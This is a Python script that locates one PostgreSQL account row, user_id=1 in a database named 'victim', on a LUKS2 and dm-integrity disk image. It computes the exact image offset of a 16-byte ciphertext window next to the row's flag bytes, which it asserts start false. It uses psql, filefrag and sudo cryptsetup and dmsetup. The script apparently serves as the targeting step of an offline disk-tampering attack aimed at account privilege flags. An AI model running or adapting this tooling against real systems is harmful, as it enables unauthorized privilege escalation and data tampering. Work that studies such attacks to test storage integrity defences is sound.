import argparse
import json
import re
import struct
import subprocess

PAGE = 8192


def psql(a, sql):
    cmd = [a.pgbin + "/psql", "-h", a.sock, "-p", str(a.port), "-U", a.user,
           "-d", a.db, "-X", "-q", "-Atc", sql]
    return subprocess.run(cmd, capture_output=True, text=True, check=True).stdout.strip()


def round_up(n, align):
    return (n + align - 1) // align * align


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--pgdata", required=True)
    ap.add_argument("--sock", required=True)
    ap.add_argument("--port", type=int, required=True)
    ap.add_argument("--user", default="postgres")
    ap.add_argument("--db", default="victim")
    ap.add_argument("--pgbin", default="/usr/lib/postgresql/18/bin")
    ap.add_argument("--img", required=True)
    ap.add_argument("--integ-mapper", required=True)
    ap.add_argument("--out", required=True)
    a = ap.parse_args()

    relfile = psql(a, "SELECT pg_relation_filepath('accounts_account');")
    ctid = psql(a, "SELECT ctid FROM accounts_account WHERE user_id=1;")
    psql(a, "CHECKPOINT;")

    block, item = map(int, re.match(r"\((\d+),(\d+)\)", ctid).groups())
    with open(f"{a.pgdata}/{relfile}", "rb") as f:
        f.seek(block * PAGE)
        page = f.read(PAGE)

    w = struct.unpack("<I", page[24 + (item - 1) * 4:][:4])[0]
    lp_off, lp_flags, lp_len = w & 0x7FFF, (w >> 15) & 0x3, (w >> 17) & 0x7FFF
    assert lp_flags == 1, f"line pointer not LP_NORMAL: {lp_flags}"
    tup = page[lp_off:lp_off + lp_len]
    t_hoff = tup[22]
    data = tup[t_hoff:]
    assert t_hoff == 24 and len(data) == 54, "unexpected tuple shape"
    assert data[52] == 0 and data[53] == 0, "flags must start false"

    window_start = lp_off + t_hoff + 40
    window = page[window_start:window_start + 16]
    window_file_off = block * PAGE + window_start

    out = subprocess.run(["filefrag", "-v", "-b512", f"{a.pgdata}/{relfile}"],
                         capture_output=True, text=True, check=True).stdout
    crypt_byte = None
    for m in re.finditer(r"^\s*\d+:\s*(\d+)\s*\.\.\s*(\d+):\s*(\d+)\s*\.\.\s*(\d+):", out, re.M):
        l0, l1, p0, _ = map(int, m.groups())
        if l0 * 512 <= window_file_off <= l1 * 512 + 511:
            crypt_byte = p0 * 512 + (window_file_off - l0 * 512)
            break
    assert crypt_byte is not None, "no FIEMAP extent covers the window"

    dump = subprocess.run(["sudo", "cryptsetup", "luksDump", f"/dev/mapper/{a.integ_mapper}"],
                          capture_output=True, text=True, check=True).stdout
    m = re.search(r"Data segments:.*?offset:\s*(\d+)\s*\[(bytes|sectors|KiB)\]", dump, re.S)
    assert m, "could not parse LUKS2 data segment offset"
    payload = int(m.group(1)) * {"bytes": 1, "sectors": 512, "KiB": 1024}[m.group(2)]

    logical_sector = (payload + crypt_byte) // 512

    sb = open(a.img, "rb").read(512)
    assert sb[0:8] == b"integrt\x00", "not a dm-integrity superblock"
    log2_interleave, tag_size = sb[9], struct.unpack("<H", sb[10:12])[0]
    journal_sections, flags, log2_spb = struct.unpack("<I", sb[12:16])[0], struct.unpack("<I", sb[24:28])[0], sb[28]
    assert (flags & 0x10) and (flags & 0x1), "superblock not in keyed fix_hmac mode"

    jss = (((512 - 12) // round_up(9 + tag_size, 8)) * 8 << log2_spb) + 8
    initial = 8 + journal_sections * jss
    n = 1 << log2_interleave
    metadata_run = round_up(tag_size << (log2_interleave - log2_spb), 8 * 512) // 512
    area, offset = divmod(logical_sector, n)
    phys_sector = initial + area * (n + metadata_run) + metadata_run + offset
    image_abs = phys_sector * 512 + (payload + crypt_byte) % 512
    assert image_abs % 16 == 0, f"window not 16B-aligned: {image_abs}"

    table = subprocess.run(["sudo", "dmsetup", "table", a.integ_mapper],
                           capture_output=True, text=True, check=True).stdout
    m = re.search(r"journal_sectors:(\d+)", table)
    assert m and int(m.group(1)) == journal_sections * jss, "journal geometry mismatch vs dm table"

    json.dump(dict(img=a.img, relfile=relfile, ctid=ctid, image_abs=image_abs,
                   sector_in_data=image_abs // 512,
                   block_index_in_sector=(image_abs % 512) // 16,
                   window_plaintext_hex=window.hex()), open(a.out, "w"), indent=2)


if __name__ == "__main__":
    main()
